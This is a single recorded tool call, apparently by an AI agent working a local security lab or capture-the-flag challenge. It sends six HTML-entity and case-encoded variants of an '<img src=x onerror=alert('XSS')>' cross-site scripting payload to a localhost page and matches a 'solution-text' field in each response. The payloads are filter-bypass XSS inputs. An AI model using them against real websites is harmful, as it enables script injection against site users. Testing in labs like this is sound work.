# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":6,"query":{"name":"{{params(payload)}}"},"regexp-match":"(solution-text'\u003e([^\u003c]{0,150})|solution-text\"\u003e([^\u003c]{0,150}))","url":"http://127.0.0.1:32816/page","variables":{"payload":["\u0026#60;img src=x onerror=alert('XSS')\u0026#62;","\u0026LT;img src=x onerror=alert('XSS')\u0026GT;","\u0026lt;img src=x onerror=alert(\\'XSS\\')\u0026gt;","\u0026lt;IMG SRC=x ONERROR=alert('XSS')\u0026gt;","\u0026lt;img/src=x/onerror=alert('XSS')\u0026gt;","\u0026lt;img src=x onerror=alert\u0026#40;'XSS'\u0026#41;\u0026gt;"]}},"identifier":"entity_variants2"}
```

